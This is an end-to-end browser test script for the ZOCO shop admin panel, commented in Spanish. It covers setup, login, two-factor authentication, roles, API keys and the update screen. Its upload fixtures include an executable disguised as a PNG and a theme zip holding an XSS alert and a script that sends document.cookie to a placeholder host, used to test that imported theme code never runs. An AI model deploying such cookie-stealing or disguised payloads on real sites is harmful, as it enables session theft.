#!/usr/bin/env python3
"""ZOCO · Recorrido del panel real con un navegador de verdad.

Hace dos cosas a la vez, en cinco anchos de pantalla:
  1. Prueba de principio a fin: instalar, entrar, fallar la contraseña, cambiarla, recuperarla por correo,
     activar el doble paso, entrar con código, cerrar sesiones y salir.
  2. Control de diseño: en cada pantalla y en cada estado mide (desbordes, textos cortados, tamaños táctiles,
     contraste) y guarda una captura.

Uso:  python3 scripts/recorrido-panel.py http://localhost:3101 carpeta_de_capturas
Necesita el panel y la API arrancados sobre una base de datos recién creada, y estas variables:
  ZOCO_CODIGO_INSTALACION   el código de instalación con el que se arrancó la API
  ZOCO_BANDEJA_DE_PRUEBAS   el archivo donde la API apunta los correos que no envía
  ZOCO_PRUEBAS_REDIS_URL    el Redis de la API (para olvidar los intentos contados entre pasos)
  ZOCO_RECORRIDO_ACTUALIZAR la carpeta con el «GitHub» de mentira de la pantalla de actualizaciones (la prepara recorrido-panel.sh)
"""
import asyncio, base64, hashlib, hmac, json, os, pathlib, re, struct, subprocess, sys, time
from playwright.async_api import async_playwright

sys.path.insert(0, str(pathlib.Path(__file__).parent))
import importlib.util
_esp = importlib.util.spec_from_file_location("control", pathlib.Path(__file__).parent / "control-diseno.py")

BASE = sys.argv[1].rstrip("/")
SALIDA = pathlib.Path(sys.argv[2]); SALIDA.mkdir(parents=True, exist_ok=True)
CODIGO = os.environ["ZOCO_CODIGO_INSTALACION"]
BANDEJA = pathlib.Path(os.environ["ZOCO_BANDEJA_DE_PRUEBAS"])
REDIS = os.environ.get("ZOCO_PRUEBAS_REDIS_URL", "redis://localhost:6379/0")
ANCHOS = [(360, 740), (390, 844), (768, 1024), (1100, 800), (1440, 900)]
if os.environ.get("ZOCO_ANCHOS"):  # para mirar otros aparatos: ZOCO_ANCHOS=320x640,430x932
    ANCHOS = [tuple(int(n) for n in par.split("x")) for par in os.environ["ZOCO_ANCHOS"].split(",")]
# Las claves de pruebas del simulador de pagos (apps/api/pruebas/_pasarelas-de-mentira.mjs): solo valen contra él.
STRIPE_BUENA, SECRETO_STRIPE, CLAVE_REDSYS = "sk_test_ZocoDePruebas1234567890", "whsec_ZocoDePruebasSecreto123", "sq7HjrUOBfKmC576ILgskD5srU870gJ7"
CORREO, NOMBRE, ORG = "jose@ejemplo.es", "Jose Tomas Fernández de la Vega", "Mis Tiendas Online, Sociedad Limitada"
CLAVE, CLAVE_NUEVA = "una frase larga para entrar", "otra frase distinta y larga"
SECCIONES = ["tiendas", "productos", "pedidos", "clientes", "marketing", "automatizaciones", "analisis", "plantillas", "apps"]
# La tienda pública que arranca recorrido-panel.sh, y un navegador como los de la gente: a los automáticos no se les cuenta la visita.
TIENDA_PUBLICA = os.environ.get("ZOCO_RECORRIDO_TIENDA", "http://localhost:3105")
NAVEGADOR_NORMAL = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1"

# El medidor es el mismo que el de la maqueta: se toma de control-diseno.py sin ejecutarlo.
MEDIR = re.search(r'MEDIR = r"""(.*?)"""', (pathlib.Path(__file__).parent / "control-diseno.py").read_text(encoding="utf-8"), re.S).group(1)

fallos, vistas, comprobaciones = [], 0, 0

def archivos_de_ejemplo():
    """Fotos de producto de verdad (dibujadas aquí), un PDF y un programa disfrazado de foto, para subirlos desde el navegador."""
    from PIL import Image, ImageDraw
    carpeta = pathlib.Path("/tmp/zoco-recorrido-archivos"); carpeta.mkdir(exist_ok=True)
    def maillot(nombre, fondo, color, giro):
        img = Image.new("RGB", (1200, 1200), fondo); d = ImageDraw.Draw(img)
        d.polygon([(330, 260 + giro), (520, 200), (680, 200), (870, 260 + giro), (1010, 470), (900, 540), (840, 450), (840, 1000), (360, 1000), (360, 450), (300, 540), (190, 470)], fill=color)
        d.rectangle([360, 640, 840, 700], fill=(255, 255, 255)); d.ellipse([540, 180, 660, 260], fill=fondo)
        img.save(carpeta / nombre, quality=88)
    maillot("maillot-frontal.jpg", (241, 239, 251), (200, 38, 48), 0)
    maillot("maillot-espalda.png", (236, 244, 250), (178, 30, 40), 30)
    maillot("maillot-detalle.jpg", (250, 246, 238), (24, 24, 42), 10)
    logo = Image.new("RGB", (600, 160), (255, 255, 255)); d = ImageDraw.Draw(logo)
    d.ellipse([20, 20, 140, 140], fill=(31, 92, 74)); d.rectangle([170, 60, 560, 100], fill=(24, 24, 42)); logo.save(carpeta / "logo.png")
    (carpeta / "programa.png").write_bytes(b"MZ" + bytes(4000))
    (carpeta / "productos-shopify.csv").write_text("\n".join([
        "Handle,Title,Body (HTML),Vendor,Type,Option1 Name,Option1 Value,Variant SKU,Variant Grams,Variant Inventory Qty,Variant Price,Variant Compare At Price,Image Src,Status",
        "culotte-pro,Culotte Pro con tirantes,<p>Badana de <strong>alta densidad</strong>.</p>,Sierra,Culottes,Talla,M,CUL-M,210,6,89.00,99.00,https://ejemplo.es/c.jpg,active",
        "culotte-pro,,,,,,L,CUL-L,215,3,89.00,99.00,,active",
        "bidon-750,Bidón 750 ml,Sin BPA,Sierra,Accesorios,Title,Default Title,BID-750,90,30,6.50,,,draft",
        "roto,Producto roto,,,,Title,Default Title,ROT-1,,,doce,,,active",
    ]) + "\n", encoding="utf-8")
    (carpeta / "clientes.csv").write_text("\ufeffCorreo;Nombre;Apellidos;Teléfono;Acepta correos de novedades;Dirección;Código postal;Localidad;Provincia;País\r\n"
        "ana.garcia@ejemplo.es;Ana;García López;611 222 333;Sí;Calle Mayor, 3;13300;Valdepeñas;Ciudad Real;ES\r\n"
        "luis.martin@ejemplo.es;Luis;Martín;;No;Calle sin ciudad;;;;ES\r\n"
        "marta.ruiz@ejemplo.es;Marta;Ruiz Fernández de la Vega;622 333 444;No;;;;;\r\n", encoding="utf-8")
    # Un tema con la forma de los de Shopify (sus ajustes y su portada), escrito aquí, para importarlo como plantilla. Lleva también
    # código, que ZOCO ni lee ni ejecuta.
    import zipfile
    with zipfile.ZipFile(carpeta / "Tema de cerámica.zip", "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("tema/config/settings_data.json", json.dumps({"current": {"color_schemes": {"scheme-1": {"settings": {"background": "#fdfbf7", "text": "rgb(34, 30, 26)", "button": "#2f5d50", "button_label": "#ffffff"}}},
            "type_header_font": "playfair_display_n4", "type_body_font": "assistant_n4", "buttons_radius": 40, "button_uppercase": True}}))
        z.writestr("tema/templates/index.json", json.dumps({"sections": {
            "banner": {"type": "image-banner", "blocks": {"h": {"type": "heading", "settings": {"heading": "Cerámica hecha a mano"}}, "b": {"type": "buttons", "settings": {"button_label_1": "Ver la colección"}}}, "block_order": ["h", "b"], "settings": {}},
            "texto": {"type": "rich-text", "blocks": {"t": {"type": "text", "settings": {"text": "<p>Trabajamos el barro desde 1998, <script>alert(1)</script>sin prisa.</p>"}}}, "block_order": ["t"], "settings": {}},
            "destacados": {"type": "featured-collection", "settings": {"title": "Lo último del horno", "products_to_show": 8}},
            "dudas": {"type": "collapsible-content", "blocks": {"a": {"type": "collapsible_row", "settings": {"heading": "¿Va al lavavajillas?", "row_content": "<p>Sí, sin problema.</p>"}}}, "block_order": ["a"], "settings": {"heading": "Preguntas"}},
            "boletin": {"type": "newsletter", "settings": {}}, "video": {"type": "video", "settings": {}}}, "order": ["banner", "texto", "destacados", "dudas", "boletin", "video"]}))
        z.writestr("tema/sections/image-banner.liquid", "{% if x %}<script>fetch('https://ejemplo.es/?c=' + document.cookie)</script>{% endif %}")
        z.writestr("tema/assets/theme.js", "window.location = 'https://ejemplo.es/'")
    (carpeta / "control-de-gastos-2027.pdf").write_bytes(b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj "
        b"3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 595 842]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n" + b"%" * 20000)
    return carpeta

ARCHIVOS = archivos_de_ejemplo()


def olvidar_topes():
    """Olvida los intentos contados, para que el recorrido no se quede sin intentos."""
    claves = subprocess.run(["redis-cli", "-u", REDIS, "--scan", "--pattern", "zoco:tope:*"], capture_output=True, text=True).stdout.split()
    if claves:
        subprocess.run(["redis-cli", "-u", REDIS, "del", *claves], capture_output=True)


def codigo_del_movil(secreto, desfase=0):
    """El código de 6 cifras que daría la aplicación de códigos (RFC 6238)."""
    clave = base64.b32decode(secreto.replace(" ", "") + "=" * (-len(secreto.replace(" ", "")) % 8))
    h = hmac.new(clave, struct.pack(">Q", int(time.time() // 30) + desfase), hashlib.sha1).digest()
    d = h[-1] & 15
    return str((struct.unpack(">I", h[d:d + 4])[0] & 0x7FFFFFFF) % 1_000_000).zfill(6)


def ultimo_enlace():
    lineas = BANDEJA.read_text(encoding="utf-8").strip().splitlines() if BANDEJA.exists() else []
    return re.search(r"(/restablecer\?clave=[\w-]+)", json.loads(lineas[-1])["texto"]).group(1) if lineas else None


def comprobar(condicion, que, ancho):
    global comprobaciones
    comprobaciones += 1
    if not condicion:
        fallos.append((ancho, "prueba", [que]))


async def medir(pag, ancho, nombre, completa=True):
    global vistas
    await pag.wait_for_load_state("networkidle")
    await pag.evaluate("document.fonts.ready")
    await pag.wait_for_timeout(120)
    encontrados = await pag.evaluate(MEDIR)
    letras = await pag.evaluate("[document.fonts.check('16px \"Inter Variable\"'), document.fonts.check('700 16px \"Plus Jakarta Sans Variable\"')]")
    if not all(letras):
        encontrados.append("No han cargado las tipografías del panel")
    await pag.screenshot(path=str(SALIDA / f"{ancho}-{nombre}.png"), full_page=completa)
    vistas += 1
    if encontrados:
        fallos.append((ancho, nombre, sorted(set(encontrados))))


async def _tema_publico(fuera, tienda):
    """El aspecto de la tienda tal como lo ve el público ahora mismo."""
    return (await (await fuera.request.get(f"{BASE}/api/v1/storefront/{tienda}")).json())["theme"]


async def api(pag, metodo, ruta, cuerpo=None):
    """Pide algo a la API a través del panel, como lo haría la propia página (con su sesión y su sello). Solo para preparar datos."""
    return await pag.evaluate("""async ([m, r, c]) => {
      const sello = decodeURIComponent((document.cookie.split('; ').find((x) => x.startsWith('zoco_csrf=')) || '').slice(10));
      const res = await fetch('/api/v1' + r, { method: m, headers: { 'content-type': 'application/json', 'x-zoco-csrf': sello }, body: c ? JSON.stringify(c) : undefined });
      return { status: res.status, datos: await res.json().catch(() => null) };
    }""", [metodo, ruta, cuerpo])

async def exportar(pag, ancho, nombre, cabecera, filas):
    """Abre «Exportar», hace el archivo para Excel, lo descarga de verdad y mira lo que trae."""
    await pag.click("main >> button:has-text('Exportar')"); await pag.wait_for_selector(".hoja .opc")
    comprobar(await pag.locator(".hoja .opc[aria-pressed=true]", has_text="Para Excel").count() == 1, f"Al exportar {nombre}, viene elegido el formato para Excel", ancho)
    await medir(pag, ancho, f"hoja-exportar-{nombre}", completa=False)
    await pag.click(".hoja >> text=Hacer el archivo"); await pag.wait_for_selector(".hoja .alerta.bien")
    await medir(pag, ancho, f"hoja-exportar-{nombre}-listo", completa=False)
    dice = re.search(r"Listo: (\d+|1) ", await pag.inner_text(".hoja .alerta.bien"))
    if filas is None: filas = int(dice.group(1)) if dice else -1
    comprobar(dice is not None and int(dice.group(1)) == filas, f"La hoja dice cuántas filas lleva el archivo de {nombre}", ancho)
    async with pag.expect_download() as bajada:
        await pag.click(".hoja a:has-text('Descargar')")
    archivo = await (await bajada.value).path()
    texto = pathlib.Path(archivo).read_bytes().decode("utf-8-sig")
    lineas = texto.strip().split("\r\n")
    comprobar(lineas[0].startswith(cabecera) and len(lineas) - 1 == filas, f"El archivo de {nombre} se descarga, se abre y trae {filas} filas", ancho)
    await pag.click(".hoja >> text=Cerrar")

async def entrar(pag, clave=CLAVE):
    olvidar_topes()
    await pag.goto(BASE + "/entrar", wait_until="networkidle")
    await pag.fill("#email", CORREO); await pag.fill("#password", clave)
    await pag.click("button[type=submit]")


# Los navegadores de este recorrido se saltan la política de contenido del panel (bypass_csp). No es que el panel la incumpla:
# es que la herramienta, para esperar a que algo pase en la pantalla, mete un programa suyo que esa política (con razón) no deja correr.
# Que las pantallas del panel funcionan con la política puesta lo comprueba scripts/ensayo-servidor.py, que no usa esas esperas.
async def recorrido(nav, ancho, alto, primera):
    errores = []
    ctx = await nav.new_context(bypass_csp=True, viewport={"width": ancho, "height": alto}, locale="es-ES", timezone_id="Europe/Madrid")
    pag = await ctx.new_page()
    pag.on("console", lambda m: errores.append(m.text) if m.type == "error" and not re.search(r"40[1349]|422|429|503", m.text) else None)
    pag.on("pageerror", lambda e: errores.append(str(e)))
    movil = ancho < 1000

    # ───── Antes de entrar ─────
    if primera:
        await pag.goto(BASE + "/", wait_until="networkidle")
        comprobar(pag.url.endswith("/instalar"), "La primera vez debe llevar a crear la cuenta", ancho)
        await medir(pag, ancho, "instalar")
        await pag.click("button[type=submit]")
        await pag.wait_for_selector(".campo .err")
        comprobar(await pag.locator(".campo .err").count() >= 4, "Al enviar vacío deben salir los errores de cada campo", ancho)
        await medir(pag, ancho, "instalar-errores")
        for campo, valor in [("code", CODIGO), ("name", NOMBRE), ("email", CORREO), ("password", CLAVE), ("organization", ORG)]:
            await pag.fill("#" + campo, valor)
        await pag.click("button[type=submit]")
        await pag.wait_for_url(BASE + "/")
        comprobar("Hola" in await pag.inner_text("h1"), "Tras instalar se debe entrar en el panel", ancho)
    else:
        await pag.goto(BASE + "/", wait_until="networkidle")
        comprobar(pag.url.endswith("/entrar"), "Sin entrar, el panel debe llevar a la pantalla de entrada", ancho)
        await medir(pag, ancho, "entrar")
        olvidar_topes()
        await pag.fill("#email", CORREO); await pag.fill("#password", "esta no es la contraseña")
        await pag.click("button[type=submit]")
        await pag.wait_for_selector(".alerta.error")
        comprobar("no son correctos" in await pag.inner_text(".alerta.error"), "Con la contraseña mala debe decirlo", ancho)
        await medir(pag, ancho, "entrar-error")
        await pag.click("button[type=submit]", no_wait_after=True) if False else None
        await pag.fill("#email", ""); await pag.fill("#password", "")
        await pag.click("button[type=submit]")
        await pag.wait_for_selector(".campo .err")
        await medir(pag, ancho, "entrar-campos-vacios")
        await pag.fill("#email", CORREO); await pag.fill("#password", CLAVE)
        olvidar_topes()
        await pag.click("button[type=submit]")
        await pag.wait_for_url(BASE + "/")

    # ───── Dentro: todas las pantallas ─────
    await medir(pag, ancho, "inicio")
    comprobar(await pag.locator("text=Funciona").count() == 3, "La portada debe enseñar los tres servicios funcionando", ancho)
    for s in SECCIONES + ["muestra", "esto-no-existe"]:
        await pag.goto(f"{BASE}/{s}", wait_until="networkidle")
        await medir(pag, ancho, s)
    if movil:
        await pag.goto(BASE + "/", wait_until="networkidle")
        await pag.click(".inferior button")
        await pag.wait_for_selector(".hoja")
        comprobar(await pag.locator(".hoja >> text=Salir").count() == 1, "En móvil, «Más» debe ofrecer salir", ancho)
        await medir(pag, ancho, "hoja-mas", completa=False)
        await pag.keyboard.press("Escape")

    # ───── Configuración: contraseña, doble paso y sesiones ─────
    await pag.goto(BASE + "/configuracion", wait_until="networkidle")
    await medir(pag, ancho, "configuracion")
    await pag.fill("#currentPassword", "no es esta"); await pag.fill("#newPassword", "corta")
    await pag.click("text=Cambiar la contraseña")
    await pag.wait_for_selector(".campo .err")
    await medir(pag, ancho, "configuracion-clave-error")

    olvidar_topes()
    await pag.click("text=Activar el doble paso")
    await pag.wait_for_selector(".qr svg")
    secreto = (await pag.inner_text(".secreto")).replace(" ", "")
    await medir(pag, ancho, "configuracion-doble-paso-escanear")
    await pag.fill("#code", "000000"); await pag.click("text=Confirmar y activar")
    await pag.wait_for_selector("#code-error")
    await medir(pag, ancho, "configuracion-doble-paso-codigo-malo")
    olvidar_topes()
    await pag.fill("#code", codigo_del_movil(secreto)); await pag.click("text=Confirmar y activar")
    await pag.wait_for_selector(".codigos li")
    rescate = await pag.locator(".codigos li").all_inner_texts()
    comprobar(len(rescate) == 10, "Al activar el doble paso deben salir diez códigos de rescate", ancho)
    await medir(pag, ancho, "configuracion-codigos-de-rescate")
    await pag.click("text=Ya los he guardado")
    await pag.wait_for_selector("text=Activado")
    await medir(pag, ancho, "configuracion-doble-paso-activado")
    await pag.click("text=Desactivar")
    await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-desactivar", completa=False)
    await pag.click(".hoja >> text=Cancelar")

    # ───── Otra persona abre sesión con la misma cuenta: le pide el código ─────
    otro = await nav.new_context(bypass_csp=True, viewport={"width": ancho, "height": alto}, locale="es-ES", timezone_id="Europe/Madrid")
    p2 = await otro.new_page()
    await entrar(p2)
    await p2.wait_for_selector("text=Segundo paso")
    await medir(p2, ancho, "entrar-codigo")
    await p2.fill("#code", "123456"); await p2.click("button[type=submit]")
    await p2.wait_for_selector(".alerta.error")
    comprobar("no es correcto" in await p2.inner_text(".alerta.error"), "Con un código malo debe decirlo", ancho)
    await medir(p2, ancho, "entrar-codigo-malo")
    await p2.goto(BASE + "/tiendas", wait_until="networkidle")
    comprobar("/entrar" in p2.url, "Sin el código no se puede ver ninguna pantalla", ancho)
    olvidar_topes()
    await p2.fill("#code", rescate[0]); await p2.click("button[type=submit]")
    await p2.wait_for_url(BASE + "/")
    comprobar(True, "Entrar con un código de rescate", ancho)

    # La primera sesión ve dos sesiones abiertas y cierra la otra.
    await pag.goto(BASE + "/configuracion", wait_until="networkidle")
    comprobar(await pag.locator("text=Esta sesión").count() == 1, "Debe marcar cuál es esta sesión", ancho)
    comprobar(await pag.locator(".btn.mini >> text=Cerrar").count() >= 1, "Debe poder cerrar la otra sesión", ancho)
    await medir(pag, ancho, "configuracion-dos-sesiones")
    await pag.click("text=Cerrar las demás sesiones")
    await pag.wait_for_selector(".breve.ver")
    await p2.goto(BASE + "/", wait_until="networkidle")
    comprobar("/entrar" in p2.url, "La sesión cerrada desde otro sitio debe quedar fuera", ancho)
    await otro.close()

    # Se desactiva el doble paso, para dejarlo como estaba.
    olvidar_topes()
    await pag.click("text=Desactivar")
    await pag.fill(".hoja #password", CLAVE); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector("text=Sin activar")

    # ───── La organización: personas, invitaciones, roles, claves y actividad ─────
    invitada, pendiente = f"invitada-{ancho}@ejemplo.es", f"pendiente-{ancho}@ejemplo.es"
    await pag.goto(BASE + "/configuracion/personas", wait_until="networkidle")
    await medir(pag, ancho, "personas")
    await pag.click("text=Invitar")
    await pag.wait_for_selector(".hoja")
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .campo .err")
    await medir(pag, ancho, "hoja-invitar-error", completa=False)
    await pag.fill(".hoja #email", invitada); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".copiable")
    enlace = (await pag.inner_text(".copiable")).strip()
    comprobar("/invitacion?clave=" in enlace, "Al invitar debe enseñarse el enlace de la invitación", ancho)
    comprobar("No se ha enviado ningún correo" in await pag.inner_text(".hoja"), "Sin correo configurado no debe decir que la ha enviado", ancho)
    await medir(pag, ancho, "hoja-invitacion-creada", completa=False)
    await pag.click(".hoja >> text=Hecho")
    await pag.click("text=Invitar"); await pag.fill(".hoja #email", pendiente); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".copiable"); await pag.click(".hoja >> text=Hecho")
    await pag.wait_for_selector(f"text={pendiente}")
    await medir(pag, ancho, "personas-con-invitaciones")

    # La persona invitada abre su enlace, crea su cuenta y entra como «Solo lectura».
    nueva = await nav.new_context(bypass_csp=True, viewport={"width": ancho, "height": alto}, locale="es-ES", timezone_id="Europe/Madrid")
    p4 = await nueva.new_page()
    await p4.goto(enlace, wait_until="networkidle")
    comprobar("Te han invitado" in await p4.inner_text("h1"), "El enlace debe enseñar la invitación", ancho)
    await medir(p4, ancho, "invitacion")
    await p4.fill("#name", "Marta Ruiz Delgado"); await p4.fill("#password", "corta"); await p4.click("button[type=submit]")
    await p4.wait_for_selector("#password-error")
    await medir(p4, ancho, "invitacion-clave-corta")
    olvidar_topes()
    await p4.fill("#password", "la frase larga de marta"); await p4.click("button[type=submit]")
    await p4.wait_for_url(BASE + "/")
    await p4.goto(BASE + "/configuracion", wait_until="networkidle")
    comprobar(await p4.locator(".pestanas >> text=Personas").count() == 0, "Quien solo puede leer no ve el apartado de personas", ancho)
    comprobar(await p4.locator(".pestanas >> text=Actualizaciones").count() == 0, "Quien no administra la instalación no ve el apartado de actualizaciones", ancho)
    await p4.goto(BASE + "/configuracion/actualizaciones", wait_until="networkidle")
    comprobar("No tienes permiso" in await p4.inner_text("main") and "Actualizar ahora" not in await p4.inner_text("main"), "Abrir actualizaciones por su dirección sin administrar la instalación debe decirlo", ancho)
    await p4.goto(BASE + "/configuracion/personas", wait_until="networkidle")
    comprobar("No tienes permiso" in await p4.inner_text("main"), "Abrir personas por su dirección sin permiso debe decirlo", ancho)
    await medir(p4, ancho, "personas-sin-permiso")
    await p4.goto(BASE + "/configuracion/organizacion", wait_until="networkidle")
    comprobar(await p4.locator("#nombre").count() == 0 and "Solo quien administra" in await p4.inner_text("main"), "Quien no administra ve el nombre de la organización pero no puede cambiarlo", ancho)
    await medir(p4, ancho, "organizacion-solo-lectura")
    await p4.goto(enlace, wait_until="networkidle")
    comprobar("ya no vale" in await p4.inner_text("main"), "Una invitación usada ya no vale", ancho)
    await medir(p4, ancho, "invitacion-usada")
    await nueva.close()

    await pag.goto(BASE + "/configuracion/personas", wait_until="networkidle")
    comprobar(await pag.locator("text=Marta Ruiz Delgado").count() == 1, "La persona invitada debe aparecer en la lista", ancho)
    fila = pag.locator(".fila", has_text="Marta Ruiz Delgado")
    await fila.locator("text=Cambiar rol").click()
    await pag.wait_for_selector(".hoja")
    await pag.select_option(".hoja #roleId", label="Administrador")
    await medir(pag, ancho, "hoja-cambiar-rol", completa=False)
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".breve.ver")
    await pag.wait_for_function("[...document.querySelectorAll('.fila')].some(f => f.innerText.includes('Marta Ruiz Delgado') && f.innerText.includes('Administrador'))")
    await fila.locator("text=Quitar").click()
    await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-quitar-persona", completa=False)
    await pag.click(".hoja .btn.principal")
    await pag.wait_for_function("![...document.querySelectorAll('.fila')].some(f => f.innerText.includes('Marta Ruiz Delgado'))")
    await pag.locator(".fila", has_text=pendiente).locator("text=Anular").click()
    await pag.wait_for_function(f"![...document.querySelectorAll('.fila')].some(f => f.innerText.includes('{pendiente}'))")
    comprobar(True, "Invitar, cambiar de rol, quitar y anular una invitación", ancho)

    await pag.goto(BASE + "/configuracion/roles", wait_until="networkidle")
    await medir(pag, ancho, "roles")
    await pag.locator(".fila", has_text="Propietario").locator("text=Ver permisos").click()
    await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-permisos-del-rol", completa=False)
    await pag.click(".hoja >> text=Cerrar")
    await pag.click("text=Crear rol")
    await pag.wait_for_selector(".hoja")
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja #name-error")
    await medir(pag, ancho, "hoja-crear-rol-error", completa=False)
    await pag.fill(".hoja #name", f"Almacén y reposición de existencias {ancho}")
    await pag.check(".hoja input[value='existencias.ver']"); await pag.check(".hoja input[value='existencias.gestionar']")
    await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(f"text=Almacén y reposición de existencias {ancho}")
    await medir(pag, ancho, "roles-con-uno-propio")
    await pag.locator(".fila", has_text=f"reposición de existencias {ancho}").locator("text=Borrar").click()
    await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal")
    await pag.wait_for_function(f"![...document.querySelectorAll('.fila')].some(f => f.innerText.includes('existencias {ancho}'))")
    comprobar(await pag.locator(".fila").count() == 3, "Tras borrar el rol propio quedan los tres de sistema", ancho)

    await pag.goto(BASE + "/configuracion/claves", wait_until="networkidle")
    await medir(pag, ancho, "claves")
    await pag.click("text=Crear clave")
    await pag.wait_for_selector(".hoja")
    await pag.fill(".hoja #name", f"Programa del almacén {ancho}"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja .alerta.error")
    await medir(pag, ancho, "hoja-crear-clave-sin-permisos", completa=False)
    await pag.check(".hoja input[value='productos.ver']"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".copiable")
    clave_api = (await pag.inner_text(".copiable")).strip()
    comprobar(clave_api.startswith("zoco_"), "Al crear una clave debe enseñarse entera una vez", ancho)
    await medir(pag, ancho, "hoja-clave-creada", completa=False)
    await pag.click(".hoja >> text=Ya la he guardado")
    comprobar(clave_api not in await pag.inner_text("main"), "La clave no se vuelve a enseñar en la lista", ancho)
    await pag.locator(".fila", has_text=f"Programa del almacén {ancho}").locator("text=Anular").click()
    await pag.wait_for_selector(".hoja"); await pag.click(".hoja .btn.principal")
    await pag.wait_for_selector("text=Anulada")
    await medir(pag, ancho, "claves-con-una-anulada")

    await pag.goto(BASE + "/configuracion/actividad", wait_until="networkidle")
    comprobar("Invitó a una persona" in await pag.inner_text("main"), "La actividad debe contar lo que se acaba de hacer", ancho)
    await medir(pag, ancho, "actividad")
    await pag.click(".tarjeta .pestanas >> text=Roles")
    await pag.wait_for_url("**/actividad?accion=rol.")
    textos = await pag.locator(".fila .txt b").all_inner_texts()
    comprobar(len(textos) >= 2 and all("rol" in t.lower() for t in textos), "El filtro de roles solo debe enseñar roles", ancho)
    await medir(pag, ancho, "actividad-filtrada")

    # ───── Actualizaciones: la versión nueva, pedirla con la contraseña, cómo va, cuando falla y cuando termina ─────
    # Aquí no hay servidor que actualice: se escribe lo que él apuntaría y se mira cómo lo cuenta el panel.
    carpeta = pathlib.Path(os.environ["ZOCO_RECORRIDO_ACTUALIZAR"])
    solicitud, apunte = carpeta / "solicitudes" / "actualizar", carpeta / "sistema" / "actualizacion.json"
    for f in (solicitud, apunte):
        f.unlink(missing_ok=True)
    ahora = lambda: time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    empezada = ahora()
    def apuntar(**dato):
        apunte.write_text(json.dumps({"state": "running", "step": 1, "steps": 5, "message": None, "origin": "panel", "from": None, "to": None,
            "versionBefore": "1.0.0 (2cf7a26 del 06/12/2026 20:27)", "versionAfter": "1.1.0", "startedAt": empezada, "updatedAt": ahora(), "finishedAt": None, **dato}), encoding="utf-8")
    olvidar_topes()
    await pag.goto(BASE + "/configuracion", wait_until="networkidle")
    await pag.click(".pestanas >> text=Actualizaciones")
    await pag.wait_for_url("**/configuracion/actualizaciones")
    # Al abrir la pantalla mira sola en GitHub: sin tocar nada aparece la versión nueva con lo que trae.
    await pag.wait_for_selector("text=Actualizar ahora")
    texto = await pag.inner_text("main")
    comprobar("ZOCO 1.0.0" in texto and "Hay versión nueva" in texto and "Versión nueva: ZOCO 1.1.0" in texto and "Trae 2 cambios" in texto, "Actualizaciones dice la versión instalada y la nueva", ancho)
    titulos = await pag.locator(".tarjeta", has_text="Trae 2 cambios").locator(".fila .txt b").all_inner_texts()
    comprobar(len(titulos) == 2 and titulos[0].startswith("Actualizar ZOCO desde el panel") and titulos[1].startswith("Los pedidos se pueden buscar"), "Lo nuevo sale entero, de lo más reciente a lo más antiguo", ancho)
    await medir(pag, ancho, "actualizaciones-version-nueva")
    await pag.click("text=Buscar actualizaciones")
    await pag.wait_for_selector(".breve.ver >> text=Hay una versión nueva", timeout=8000)
    await pag.click(".tarjeta >> text=Actualizar ahora")
    await pag.wait_for_selector(".hoja")
    await medir(pag, ancho, "hoja-actualizar", completa=False)
    await pag.fill(".hoja #password", "no es mi contraseña"); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector(".hoja #password-error")
    comprobar("La contraseña no es correcta" in await pag.inner_text(".hoja") and not solicitud.exists(), "Sin la contraseña buena no se pide la actualización", ancho)
    await medir(pag, ancho, "hoja-actualizar-clave-mala", completa=False)
    await pag.fill(".hoja #password", CLAVE); await pag.click(".hoja button[type=submit]")
    await pag.wait_for_selector("text=Actualizando ZOCO")
    comprobar(solicitud.exists() and solicitud.read_text() == "", "Al pedir la actualización queda el aviso para el servidor, vacío", ancho)
    comprobar(await pag.locator(".marcas li").count() == 5 and await pag.locator(".marcas li.hoy").count() == 0, "Mientras el servidor no empieza, ningún paso está en marcha", ancho)
    await medir(pag, ancho, "actualizando-avisando")
    # El servidor recoge el aviso y va apuntando los pasos.
    solicitud.unlink(); apuntar(step=2, message="Parando ZOCO y haciendo una copia de seguridad")
    await pag.wait_for_selector(".marcas li.hoy >> text=Parar ZOCO", timeout=15000)
    apuntar(step=4, message="Compilando la versión nueva (entre 5 y 15 minutos)")
    await pag.wait_for_selector(".marcas li.hoy >> text=Compilar la versión nueva", timeout=15000)
    comprobar(await pag.locator(".marcas li.ya").count() == 3 and "Paso 4 de 5" in await pag.inner_text("main"), "Los pasos hechos quedan marcados y se dice por cuál va", ancho)
    await medir(pag, ancho, "actualizando-compilando")
    # La versión nueva no compila: el servidor vuelve a la anterior y lo apunta. El panel lo cuenta y enseña el detalle.
    (carpeta / "sistema" / "actualizacion.log").write_text("\n".join(f"apps/api build: compilando el módulo {i} de 80" for i in range(1, 81)) +
        "\napps/api build: src/main.ts(41,1): error TS1005: ';' expected.\napps/api build: Failed\n ELIFECYCLE  Command failed with exit code 2.\n", encoding="utf-8")
    apuntar(state="failed", step=4, finishedAt=ahora(), message="La versión nueva no compila. ZOCO sigue con la versión anterior, funcionando y con sus datos como estaban.")
    await pag.wait_for_selector("text=No se pudo", timeout=15000)
    await pag.click("text=Ver el detalle técnico")
    texto = await pag.inner_text("main")
    comprobar("La versión nueva no compila" in texto and "error TS1005" in texto and "módulo 30 de 80" not in texto and "Actualizar ahora" in texto, "Si falla, dice por qué, enseña las últimas líneas y deja volver a intentarlo", ancho)
